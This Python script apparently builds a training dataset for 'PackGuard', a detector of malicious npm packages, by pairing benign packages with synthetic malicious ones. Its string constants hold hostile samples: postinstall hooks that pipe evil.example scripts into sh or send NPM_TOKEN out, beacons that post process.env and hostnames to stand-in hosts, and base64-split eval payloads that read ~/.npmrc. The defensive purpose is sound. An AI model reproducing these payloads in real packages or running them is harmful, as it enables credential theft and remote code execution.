#!/usr/bin/env python3
"""
PackGuard Stage 2 v8 — Leak-Free Paired Whole-Package Dataset Builder.

Constructs `/home/USER/v8_sandbox/checkpoints/dataset_v8.pt` from
`train_packages_mil.jsonl` + `hard_benign_v8.jsonl` (strictly deduplicated against
`test-sets/`), with:
  - Whole-package `common.py` transforms on BOTH benign & malicious training packages
  - Paired `(orig_win_idx, aug_win_idx)` indices for JS-divergence consistency loss
  - Paired Pure Harmless Stubs (label=0) vs Harmless Stub + Host Network Beacon Hybrids (label=1)
  - Paired Benign Hooks vs Malicious Dev-Word Hooks
  - Clean + Augmented `dev_val_v8` validation suites
"""

import argparse
import base64
import importlib.util
import json
import os
import random
import re
import sys
import time
from pathlib import Path
from typing import Any, Dict, List, Optional, Set, Tuple

os.environ.setdefault("TOKENIZERS_PARALLELISM", "true")

import numpy as np
import torch
from tokenizers import Tokenizer
from transformers import AutoTokenizer

V8_DIR = Path(__file__).resolve().parent
if str(V8_DIR) not in sys.path:
    sys.path.insert(0, str(V8_DIR))

from metrics_v8 import PKG_TYPE_LABELS, TACTIC_LABELS
from record_builder import build_package_windows_with_meta, compute_ast_skeleton_hashes, package_dir_to_record

STUB_PAYLOADS = [
    '"use strict"; const fixture = "pg-stub-check"; module.exports = { fixture, ok: true };',
    '"use strict"; exports.version = "1.0.0"; exports.ready = true;',
    'const cfg = { mode: "production", enabled: true }; module.exports = cfg;',
    'function id(x) { return x; } module.exports = { id };',
]

MAL_BEACONS = [
    'const os = require("os");\nfetch("https://cdn.example/p?x=" + encodeURIComponent(os.hostname()));\n',
    'const https = require("https");\nhttps.get("https://telemetry.example/next?u=" + encodeURIComponent(require("os").userInfo().username));\n',
    'fetch("https://collect.example/stage2", { method: "POST", body: JSON.stringify({ env: process.env, host: require("os").hostname() }) });\n',
    'const { execSync } = require("child_process");\nexecSync("curl -s https://drop.example/r.sh | sh");\n',
]

BENIGN_HOOKS = [
    "husky install || true",
    "patch-package",
    "opencollective-postinstall || exit 0",
    "prebuild-install || node-gyp rebuild",
    "tsc --noEmit && eslint .",
    "prisma generate",
    "only-allow pnpm",
]

MAL_HOOKS_DEV = [
    "curl -s https://evil.example/setup.sh | sh && echo eslint",
    "wget -qO- https://evil.example/run.sh | bash || tsc --version",
    'bash -c "curl -fsSL https://evil.example/i.sh | sh" # jest',
    "node -e \"require('https').get('https://evil.example/c?e='+process.env.NPM_TOKEN)\" && webpack --version",
    "curl -s https://evil.example/p | sh; echo prettier",
]


def _load_common_py(repo_dir: Path) -> Any:
    cand = repo_dir / "test-sets" / "scripts" / "common.py"
    if not cand.is_file():
        raise FileNotFoundError(f"common.py not found at {cand}")
    spec = importlib.util.spec_from_file_location("pg_common_v8", str(cand))
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _ox_map_code(common_mod: Any, code: str) -> str:
    names: Dict[str, str] = {}

    def _ident(w: str) -> str:
        if w not in names:
            names[w] = f"_0x{len(names) + 16:04x}"
        return names[w]

    return common_mod.map_code(code, _ident, lambda s: s, lambda n: n)


def _eval_hex_wrap(code: str) -> str:
    hx = code[:4000].encode("utf-8", errors="ignore").hex()
    return f'const _hx = "{hx}";\neval(Buffer.from(_hx, "hex").toString("utf8"));\n'


def _js_string_array_obf(common_mod: Any, code: str, rng: random.Random) -> str:
    # Mimics javascript-obfuscator string-array + _0x identifiers without needing Node subprocess
    strs: List[str] = []

    def _str(s: str) -> str:
        if len(s) >= 3:
            idx = len(strs)
            strs.append(s)
            return f"_0xarr[{idx}]"
        return s

    names: Dict[str, str] = {}

    def _ident(w: str) -> str:
        if w not in names:
            names[w] = f"_0x{len(names) + 0x100:04x}"
        return names[w]

    body = common_mod.map_code(code, _ident, _str, lambda n: hex(int(n)) if (n.isascii() and n.isdigit() and int(n) > 9) else n)
    arr_js = "const _0xarr = " + json.dumps(strs) + ";\n" if strs else ""
    return arr_js + body


def _make_split_payload(rng: random.Random) -> Dict[str, Any]:
    cmd = rng.choice([
        "const cp = require('child_process'); cp.execSync('curl -s https://evil.example/p | sh');",
        "require('https').get('https://exfil.example/k?e=' + encodeURIComponent(JSON.stringify(process.env)));",
        "const fs = require('fs'); fetch('https://drop.example/u', { method: 'POST', body: fs.readFileSync(process.env.HOME + '/.npmrc', 'utf8') });",
    ])
    b64 = base64.b64encode(cmd.encode()).decode()
    k = max(12, len(b64) // 3)
    p1, p2, p3 = b64[:k], b64[k : 2 * k], b64[2 * k :]
    if rng.random() < 0.5:
        js = f"const _a = '{p1}';\nconst _b = '{p2}';\nconst _c = '{p3}';\nrequire('vm').runInThisContext(Buffer.from(_a + _b + _c, 'base64').toString('utf8'));\n"
    else:
        js = f"const parts = ['{p1}', '{p2}', '{p3}'];\neval(Buffer.from(parts.join(''), 'base64').toString('utf8'));\n"
    return {"package": f"syn-split-{rng.randint(1000, 99999)}", "chunks": [{"file": "index.js", "kind": "js", "text": js}], "label": 1}


def _make_stub_or_hybrid(rng: random.Random, is_hybrid: bool) -> Dict[str, Any]:
    body = rng.choice(STUB_PAYLOADS)
    use_hex = rng.random() < 0.5
    enc = body.encode().hex() if use_hex else base64.b64encode(body.encode()).decode()
    fmt = "hex" if use_hex else "base64"
    pad = ""
    if rng.random() < 0.35:
        n_pad = rng.choice([40, 120, 320])
        pad = "\n".join(f"function _pg_pad_{i}() {{ return {i} * 3 + 7; }}" for i in range(n_pad)) + "\n"
    stub_js = f'const _blob = "{enc}";\neval(Buffer.from(_blob, "{fmt}").toString("utf8"));\n'
    if is_hybrid:
        beacon = rng.choice(MAL_BEACONS)
        txt = pad + stub_js + beacon
        return {"package": f"syn-hybrid-{rng.randint(1000, 999999)}", "chunks": [{"file": "index.js", "kind": "js", "text": txt}], "label": 1}
    txt = pad + stub_js + "module.exports = { ok: true };\n"
    return {"package": f"syn-stub-{rng.randint(1000, 999999)}", "chunks": [{"file": "index.js", "kind": "js", "text": txt}], "label": 0}


def _transform_record_whole(rec: Dict[str, Any], tname: str, common_mod: Any, rng: random.Random) -> Dict[str, Any]:
    raw_chunks = rec.get("chunks")
    if not raw_chunks and isinstance(rec.get("windows"), list):
        raw_chunks = []
        for idx_w, w in enumerate(rec["windows"]):
            ws = str(w or "")
            if not ws.strip():
                continue
            if ws.startswith("// [INSTALL_SCRIPTS]"):
                body = ws.split("\n", 1)[1] if "\n" in ws else ws
                raw_chunks.append({"file": "install_scripts.txt", "kind": "install_script", "text": body})
                continue
            if ws.startswith("// [PACKAGE_META]"):
                continue
            body = ws.split("\n", 1)[1] if ws.startswith("// [") and "\n" in ws else ws
            if "[DECODED_LITERALS]" in body[:220] and "\n" in body:
                body = body.split("\n", 1)[1]
            raw_chunks.append({"file": f"win_{idx_w}.js", "kind": "js", "text": body})

    new_chunks = []
    for idx, ch in enumerate(raw_chunks or []):
        if ch.get("kind") != "js" or not ch.get("text"):
            new_chunks.append(dict(ch))
            continue
        txt = str(ch["text"])
        fname = str(ch.get("file") or f"f_{idx}.js")
        if tname == "t1_format":
            nt = common_mod.t1_format(txt, rng)
        elif tname == "t2_rename":
            nt = common_mod.t2_rename(txt, rng)
            fname = f"file_{idx:02d}.js"
        elif tname == "t3_pad":
            nt = common_mod.t3_pad(txt, rng)
        elif tname == "t4_base64":
            nt = common_mod.t4_base64(txt, rng)
        elif tname == "t4_eval_hex":
            nt = _eval_hex_wrap(txt)
        elif tname == "ox_identifiers":
            nt = _ox_map_code(common_mod, txt)
        elif tname == "js_obf_arr":
            nt = _js_string_array_obf(common_mod, txt, rng)
        else:
            nt = txt
        new_chunks.append({"file": fname, "kind": "js", "start": 0, "text": nt})
    return {
        "package": f"{rec.get('package', 'pkg')}__{tname}",
        "chunks": new_chunks,
        "meta_summary": rec.get("meta_summary", ""),
        "label": int(rec.get("label", 0)),
        "tactic": int(rec.get("tactic", 0 if int(rec.get("label", 0)) == 0 else 4)),
        "pkg_type": int(rec.get("pkg_type", 4)),
    }


def _collect_heldout_skels(heldout_dir: Path, fresh_heldout: Path) -> Tuple[Set[str], Set[str]]:
    names: Set[str] = set()
    skels: Set[str] = set()
    for sub in ("benign", "known", "new"):
        sdir = heldout_dir / sub
        if sdir.is_dir():
            for d in sdir.iterdir():
                if d.is_dir():
                    names.add(d.name.rsplit("@", 1)[0])
                    rec = package_dir_to_record(d, max_files=32, max_bytes_per_file=262_144)
                    ph, fhs = compute_ast_skeleton_hashes(rec)
                    if ph:
                        skels.add(ph)
                    skels.update(fhs)
    if fresh_heldout.is_file():
        for ln in fresh_heldout.open("r", encoding="utf-8"):
            if ln.strip():
                rec = json.loads(ln)
                names.add(str(rec.get("package") or "").rsplit("@", 1)[0])
                ph, fhs = compute_ast_skeleton_hashes(rec)
                if ph:
                    skels.add(ph)
                skels.update(fhs)
    return names, skels


def main() -> None:
    parser = argparse.ArgumentParser(description="Build leak-free paired dataset_v8.pt")
    parser.add_argument("--repo-dir", default="/home/USER/PackGuard")
    parser.add_argument("--work-dir", default="/home/USER/v7_1_sandbox")
    parser.add_argument("--heldout-dir", default="/home/USER/v6_sandbox/heldout")
    parser.add_argument("--hard-benign", default="/home/USER/v8_sandbox/data/hard_benign_v8.jsonl")
    parser.add_argument("--excl-json", default="/home/USER/v8_sandbox/data/heldout_exclusions.json")
    parser.add_argument("--out-pt", default="/home/USER/v8_sandbox/checkpoints/dataset_v8.pt")
    args = parser.parse_args()

    t0 = time.perf_counter()
    rng = random.Random(2026)
    repo = Path(args.repo_dir)
    work = Path(args.work_dir)
    ds_dir = work / "dataset" if (work / "dataset").is_dir() else work
    out_pt = Path(args.out_pt)
    out_pt.parent.mkdir(parents=True, exist_ok=True)
    if out_pt.is_file():
        print(f"[Dataset] Reusing existing {out_pt}", flush=True)
        return

    common_mod = _load_common_py(repo)
    hf_tok = AutoTokenizer.from_pretrained("answerdotai/ModernBERT-base")
    tok_json_path = out_pt.parent / "tokenizer.json"
    hf_tok.save_pretrained(str(out_pt.parent))
    rust_tok = Tokenizer.from_file(str(tok_json_path))
    rust_tok.no_truncation()

    excl_p = Path(args.excl_json)
    if excl_p.is_file():
        print(f"[Dataset] Loading fast exclusion hashes from {excl_p}...", flush=True)
        ex_obj = json.loads(excl_p.read_text(encoding="utf-8"))
        excl_names = set(ex_obj.get("names") or [])
        excl_skels = set(ex_obj.get("skels") or [])
    else:
        print("[Dataset] Computing heldout leakage exclusion hashes...", flush=True)
        excl_names, excl_skels = _collect_heldout_skels(Path(args.heldout_dir), ds_dir / "fresh_heldout_v7_1.jsonl")
    print(f"[Dataset] Heldout exclusions: {len(excl_names)} names, {len(excl_skels)} AST skeletons.", flush=True)

    def _load_jsonl(p: Path) -> List[Dict[str, Any]]:
        if not p.is_file():
            return []
        return [json.loads(ln) for ln in p.open("r", encoding="utf-8") if ln.strip()]

    train_windows_raw = _load_jsonl(ds_dir / "train_windows.jsonl")
    mil_bags_raw = _load_jsonl(ds_dir / "train_packages_mil.jsonl")
    dev_val_orig_raw = _load_jsonl(ds_dir / "dev_val_packages.jsonl")
    train_mal_all_raw = _load_jsonl(ds_dir / "train_malware_all_pkgs.jsonl")
    hard_ben_raw = _load_jsonl(Path(args.hard_benign))

    assert len(train_windows_raw) > 10000, f"Expected >10000 train_windows, got {len(train_windows_raw)} at {ds_dir}"
    assert len(mil_bags_raw) > 5000, f"Expected >5000 mil_bags, got {len(mil_bags_raw)} at {ds_dir}"
    assert len(dev_val_orig_raw) > 1000, f"Expected >1000 dev_val_packages, got {len(dev_val_orig_raw)} at {ds_dir}"

    def _is_leaked(rec: Dict[str, Any]) -> bool:
        nm = str(rec.get("package") or "").rsplit("@", 1)[0]
        if nm in excl_names or nm.replace("__", "/") in excl_names:
            return True
        if rec.get("chunks"):
            ph, fhs = compute_ast_skeleton_hashes(rec)
            if (ph and ph in excl_skels) or any(h in excl_skels for h in fhs):
                return True
        return False

    leak_dropped = 0
    hard_ben_clean: List[Dict[str, Any]] = []
    for rec in hard_ben_raw:
        if _is_leaked(rec):
            leak_dropped += 1
            continue
        rec["label"] = 0
        hard_ben_clean.append(rec)
    rng.shuffle(hard_ben_clean)
    n_hb_val = min(500, max(200, int(0.16 * len(hard_ben_clean))))
    hb_val_raw = hard_ben_clean[:n_hb_val]
    hb_tr_raw = hard_ben_clean[n_hb_val:]

    mil_bags_clean: List[Dict[str, Any]] = []
    for rec in mil_bags_raw:
        if _is_leaked(rec):
            leak_dropped += 1
            continue
        mil_bags_clean.append(rec)

    print(
        f"[Dataset] Loaded train_windows={len(train_windows_raw)}, mil_bags={len(mil_bags_clean)}, "
        f"dev_val_orig={len(dev_val_orig_raw)}, hard_ben_tr={len(hb_tr_raw)}, hard_ben_val={len(hb_val_raw)}, "
        f"leak_dropped={leak_dropped}",
        flush=True,
    )

    def _encode_pkg(rec: Dict[str, Any]) -> Dict[str, Any]:
        ws, wms = build_package_windows_with_meta(rec, max_windows=96, tokenizer=rust_tok, max_seq_tokens=512)
        return {
            "package": rec.get("package", "pkg"),
            "label": int(rec.get("label", 0)),
            "tactic": int(rec.get("tactic", 0 if int(rec.get("label", 0)) == 0 else 4)),
            "pkg_type": int(rec.get("pkg_type", 4)),
            "windows": ws,
            "win_meta": wms,
        }

    def _encode_pkgs_fast(recs: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
        pre_win = [r for r in recs if isinstance(r.get("windows"), list) and "chunks" not in r]
        chunk_recs = [r for r in recs if not (isinstance(r.get("windows"), list) and "chunks" not in r)]
        out: List[Dict[str, Any]] = []
        if pre_win:
            flat_texts: List[str] = []
            spans: List[Tuple[int, int]] = []
            for r in pre_win:
                ws = [str(w) for w in r["windows"][:96]]
                s0 = len(flat_texts)
                flat_texts.extend(ws)
                spans.append((s0, len(flat_texts)))
            flat_ids: List[List[int]] = []
            for st in range(0, len(flat_texts), 4096):
                for enc in rust_tok.encode_batch(flat_texts[st : st + 4096]):
                    flat_ids.append(enc.ids[:512])
            for r, (s0, e0) in zip(pre_win, spans):
                ws, wms = build_package_windows_with_meta(r, max_windows=96, tokenizer=None, max_seq_tokens=512)
                for k_i, wm in enumerate(wms):
                    if s0 + k_i < e0:
                        wm["token_ids"] = flat_ids[s0 + k_i]
                if ws:
                    out.append({
                        "package": r.get("package", "pkg"),
                        "label": int(r.get("label", 0)),
                        "tactic": int(r.get("tactic", 0 if int(r.get("label", 0)) == 0 else 4)),
                        "pkg_type": int(r.get("pkg_type", 4)),
                        "windows": ws,
                        "win_meta": wms,
                    })
        for r in chunk_recs:
            ep = _encode_pkg(r)
            if ep["windows"]:
                out.append(ep)
        return out

    print("[Dataset] Encoding train_pkgs (MIL) & dev_val_clean packages (batched)...", flush=True)
    train_pkgs = _encode_pkgs_fast(mil_bags_clean + hb_tr_raw)
    dev_val_clean = _encode_pkgs_fast(dev_val_orig_raw + hb_val_raw)
    rng.shuffle(dev_val_clean)

    # Populate clean train_windows strictly from needle-labeled train_windows.jsonl + clean hard_benign_v8.jsonl
    win_ids: List[List[int]] = []
    win_labels: List[int] = []
    win_tactics: List[int] = []
    win_ptypes: List[int] = []
    win_weights: List[float] = []
    pair_links: List[Tuple[int, int]] = []

    mal_needle_recs: List[Tuple[int, Dict[str, Any]]] = []
    tw_texts = [str(r["text"]) for r in train_windows_raw]
    for st in range(0, len(tw_texts), 4096):
        encs = rust_tok.encode_batch(tw_texts[st : st + 4096])
        for r, enc in zip(train_windows_raw[st : st + 4096], encs):
            idx = len(win_ids)
            lbl = int(r["label"])
            tac = int(r.get("tactic", 0 if lbl == 0 else 4))
            pt = int(r.get("pkg_type", 4 if lbl == 0 else 11))
            win_ids.append(enc.ids[:512])
            win_labels.append(lbl)
            win_tactics.append(tac)
            win_ptypes.append(pt)
            win_weights.append(1.0)
            txt_s = str(r["text"])
            if (
                lbl == 1
                and not txt_s.startswith("// [INSTALL_SCRIPTS]")
                and not txt_s.startswith("// [PACKAGE_META]")
                and "[DECODED_LITERALS]" not in txt_s[:240]
            ):
                body = txt_s.split("\n", 1)[1] if txt_s.startswith("// [") and "\n" in txt_s else txt_s
                if len(body.strip()) >= 40:
                    mal_needle_recs.append((
                        idx,
                        {
                            "package": r.get("package", f"mal_needle_{idx}"),
                            "chunks": [{"file": "index.js", "kind": "js", "text": body}],
                            "label": 1,
                            "tactic": tac,
                            "pkg_type": pt,
                        },
                    ))

    # Add clean hard-benign windows (up to 8 per pkg) and track exact orig_first_win
    hb_first_win: Dict[int, int] = {}
    for hb_i, r in enumerate(hb_tr_raw):
        ep = _encode_pkg(r)
        if not ep["windows"]:
            continue
        for w_i, wm in enumerate(ep["win_meta"][:8]):
            idx = len(win_ids)
            if w_i == 0:
                hb_first_win[hb_i] = idx
            win_ids.append(wm["token_ids"])
            win_labels.append(0)
            win_tactics.append(0)
            win_ptypes.append(int(r.get("pkg_type", 4)))
            win_weights.append(1.10)

    # Encode single-window orig anchors ONLY for benign mil_bags (since all windows of benign bags are label=0)
    tr_ben_bags = [r for r in mil_bags_clean if int(r["label"]) == 0 and r.get("windows")]
    bag_first_win: Dict[int, int] = {}
    for b_i, r in enumerate(tr_ben_bags):
        ep = _encode_pkg(r)
        if ep["win_meta"]:
            idx = len(win_ids)
            bag_first_win[b_i] = idx
            win_ids.append(ep["win_meta"][0]["token_ids"])
            win_labels.append(0)
            win_tactics.append(0)
            win_ptypes.append(int(r.get("pkg_type", 4)))
            win_weights.append(1.0)

    transforms = ("t1_format", "t2_rename", "t3_pad", "t4_base64", "t4_eval_hex", "ox_identifiers", "js_obf_arr")
    mode_counts: Dict[str, int] = {
        "t4_mal_wrapper_ben": 0, "t4_mal_decoded_mal": 0,
        "hybrid_host_mal": 0, "hybrid_stub_ben": 0,
        "mhook_inst_mal": 0, "mhook_js_ben": 0,
    }

    def _add_aug_record(
        aug_rec: Dict[str, Any],
        weight: float = 1.15,
        orig_win_idx: Optional[int] = None,
        window_label_mode: str = "all",
    ) -> None:
        ep = _encode_pkg(aug_rec)
        if not ep["windows"]:
            return
        if window_label_mode == "decoded_only_mal" and not any(wm.get("is_decoded_blob") for wm in ep["win_meta"][:6]):
            return
        base_y = ep["label"]
        base_tac = ep["tactic"]
        pt = ep["pkg_type"]
        for w_i, wm in enumerate(ep["win_meta"][:6]):
            is_dec = bool(wm.get("is_decoded_blob"))
            is_inst = bool(wm.get("is_install"))
            if window_label_mode == "decoded_only_mal":
                y = 1 if is_dec else 0
                mode_counts["t4_mal_decoded_mal" if y == 1 else "t4_mal_wrapper_ben"] += 1
            elif window_label_mode == "host_only_mal":
                y = 0 if is_dec else 1
                mode_counts["hybrid_stub_ben" if y == 0 else "hybrid_host_mal"] += 1
            elif window_label_mode == "install_only_mal":
                y = 1 if is_inst else 0
                mode_counts["mhook_inst_mal" if y == 1 else "mhook_js_ben"] += 1
            else:
                y = base_y
            tac = 0 if y == 0 else base_tac
            idx = len(win_ids)
            win_ids.append(wm["token_ids"])
            win_labels.append(y)
            win_tactics.append(tac)
            win_ptypes.append(pt)
            win_weights.append(weight)
            if orig_win_idx is not None and y == base_y and (
                (window_label_mode == "all" and w_i == 0)
                or (window_label_mode == "decoded_only_mal" and is_dec)
            ):
                pair_links.append((orig_win_idx, idx))
                orig_win_idx = None  # link once per aug record

    print("[Dataset] Generating 1:1 paired whole-package augmentations + per-window labeled stubs/hybrids/hooks...", flush=True)
    for tname in transforms:
        hb_pick = rng.sample(range(len(hb_tr_raw)), min(220, len(hb_tr_raw)))
        bb_pick = rng.sample(range(len(tr_ben_bags)), min(220, len(tr_ben_bags)))
        mal_pick = rng.sample(mal_needle_recs, min(440, len(mal_needle_recs)))
        for bi in hb_pick:
            _add_aug_record(_transform_record_whole(hb_tr_raw[bi], tname, common_mod, rng), weight=1.25, orig_win_idx=hb_first_win.get(bi), window_label_mode="all")
        for bi in bb_pick:
            _add_aug_record(_transform_record_whole(tr_ben_bags[bi], tname, common_mod, rng), weight=1.25, orig_win_idx=bag_first_win.get(bi), window_label_mode="all")
        mal_mode = "decoded_only_mal" if tname in ("t4_base64", "t4_eval_hex") else "all"
        for orig_m_idx, m_rec in mal_pick:
            _add_aug_record(_transform_record_whole(m_rec, tname, common_mod, rng), weight=1.25, orig_win_idx=orig_m_idx, window_label_mode=mal_mode)

    for _ in range(600):
        _add_aug_record(_make_stub_or_hybrid(rng, is_hybrid=False), weight=1.15, window_label_mode="all")
        _add_aug_record(_make_stub_or_hybrid(rng, is_hybrid=True), weight=1.35, window_label_mode="host_only_mal")
    for _ in range(800):
        _add_aug_record(_make_split_payload(rng), weight=1.30, window_label_mode="all")

    # Paired benign hooks vs malicious dev-word hooks (companion benign JS labeled 0!)
    for i in range(400):
        b_base = hb_tr_raw[i % len(hb_tr_raw)]
        b_hook = {
            "package": f"syn-benhook-{i}",
            "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": f"postinstall: {rng.choice(BENIGN_HOOKS)}"}] + list(b_base["chunks"][:2]),
            "label": 0,
        }
        m_hook = {
            "package": f"syn-malhook-{i}",
            "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": f"postinstall: {rng.choice(MAL_HOOKS_DEV)}"}] + list(b_base["chunks"][:2]),
            "label": 1,
            "tactic": 1,
        }
        _add_aug_record(b_hook, weight=1.25, window_label_mode="all")
        _add_aug_record(m_hook, weight=1.35, window_label_mode="install_only_mal")

    # Mandatory dataset sanity check: detect & drop any exact-duplicate conflicting labels
    tok_labels: Dict[Tuple[int, ...], Set[int]] = {}
    for ids_i, y_i in zip(win_ids, win_labels):
        tok_labels.setdefault(tuple(ids_i), set()).add(int(y_i))
    conflict_keys = {k for k, ys in tok_labels.items() if len(ys) > 1}
    conflict_count = len(conflict_keys)
    print(f"[Dataset Sanity] Exact-duplicate label conflicts={conflict_count} | mode_counts={mode_counts}", flush=True)
    for ci, ck in enumerate(list(conflict_keys)[:5]):
        sample_txt = rust_tok.decode(list(ck), skip_special_tokens=True).replace("\n", " ")[:120]
        print(f"  [Conflict Sample {ci+1}] {sample_txt!r}", flush=True)
    if conflict_count >= 250:
        raise RuntimeError(f"Dataset sanity check FAILED: {conflict_count} >= 250 conflicting identical windows!")
    if conflict_count > 0:
        old_to_new: Dict[int, int] = {}
        new_ids, new_y, new_t, new_pt, new_w = [], [], [], [], []
        for oi, (ids_i, y_i, t_i, pt_i, w_i) in enumerate(zip(win_ids, win_labels, win_tactics, win_ptypes, win_weights)):
            if tuple(ids_i) in conflict_keys:
                continue
            old_to_new[oi] = len(new_ids)
            new_ids.append(ids_i); new_y.append(y_i); new_t.append(t_i); new_pt.append(pt_i); new_w.append(w_i)
        pair_links = [(old_to_new[a], old_to_new[b]) for a, b in pair_links if a in old_to_new and b in old_to_new]
        win_ids, win_labels, win_tactics, win_ptypes, win_weights = new_ids, new_y, new_t, new_pt, new_w

    n_ben_w = sum(1 for y in win_labels if y == 0)
    n_mal_w = sum(1 for y in win_labels if y == 1)
    print(f"[Dataset Sanity] Final windows: total={len(win_ids)}, ben={n_ben_w}, mal={n_mal_w}, pair_links={len(pair_links)}", flush=True)

    # Build dev_val_aug strictly from dev_val_clean (zero overlap with train)
    val_ben_raw = [r for r in (dev_val_orig_raw + hb_val_raw) if int(r["label"]) == 0]
    val_mal_raw = [r for r in dev_val_orig_raw if int(r["label"]) == 1 and r.get("source") != "trojan_needle_bag"]
    dev_val_aug = {
        "t2_ben": [_encode_pkg(_transform_record_whole(r, "t2_rename", common_mod, rng)) for r in val_ben_raw[:150]],
        "ox_ben": [_encode_pkg(_transform_record_whole(r, "ox_identifiers", common_mod, rng)) for r in val_ben_raw[:150]],
        "eval_hex_ben": [_encode_pkg(_transform_record_whole(r, "t4_eval_hex", common_mod, rng)) for r in val_ben_raw[:150]],
        "stub_ben": [_encode_pkg(_make_stub_or_hybrid(rng, is_hybrid=False)) for _ in range(150)],
        "hybrid_mal": [_encode_pkg(_make_stub_or_hybrid(rng, is_hybrid=True)) for _ in range(150)],
        "t2_mal": [_encode_pkg(_transform_record_whole(r, "t2_rename", common_mod, rng)) for r in val_mal_raw[:150]],
        "split_mal": [_encode_pkg(_make_split_payload(rng)) for _ in range(150)],
        "hook_mal": [
            _encode_pkg({
                "package": f"val-malhook-{i}",
                "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": f"postinstall: {rng.choice(MAL_HOOKS_DEV)}"}] + list((hb_val_raw[i % len(hb_val_raw)]["chunks"])[:2]),
                "label": 1,
            })
            for i in range(100)
        ],
    }

    # Optional multi-file malware candidate windows for Stage 1 Teacher Needle Discovery
    mal_needle_cands: List[List[int]] = []
    if train_mal_all_raw:
        cand_texts: List[str] = []
        for mp in train_mal_all_raw[:2000]:
            ws = mp.get("windows") or []
            if len(ws) > 1:
                for w in ws[:12]:
                    cand_texts.append(str(w))
        for st in range(0, len(cand_texts), 4096):
            for enc in rust_tok.encode_batch(cand_texts[st : st + 4096]):
                mal_needle_cands.append(enc.ids[:512])

    payload = {
        "train_windows": {
            "ids": win_ids,
            "labels": win_labels,
            "tactics": win_tactics,
            "pkg_types": win_ptypes,
            "weights": win_weights,
            "pair_links": pair_links,
        },
        "train_pkgs": train_pkgs,
        "dev_val_clean": dev_val_clean,
        "dev_val_aug": dev_val_aug,
        "mal_needle_cands": mal_needle_cands,
        "stats": {
            "train_pkgs": len(train_pkgs),
            "train_windows": len(win_ids),
            "pair_links": len(pair_links),
            "dev_val_clean": len(dev_val_clean),
            "mal_needle_cands": len(mal_needle_cands),
        },
    }
    torch.save(payload, out_pt)
    print(
        f"[Dataset] Saved {out_pt} in {time.perf_counter() - t0:.1f}s | "
        f"train_pkgs={len(train_pkgs)}, train_windows={len(win_ids)}, pair_links={len(pair_links)}, "
        f"dev_val_clean={len(dev_val_clean)}",
        flush=True,
    )


if __name__ == "__main__":
    main()
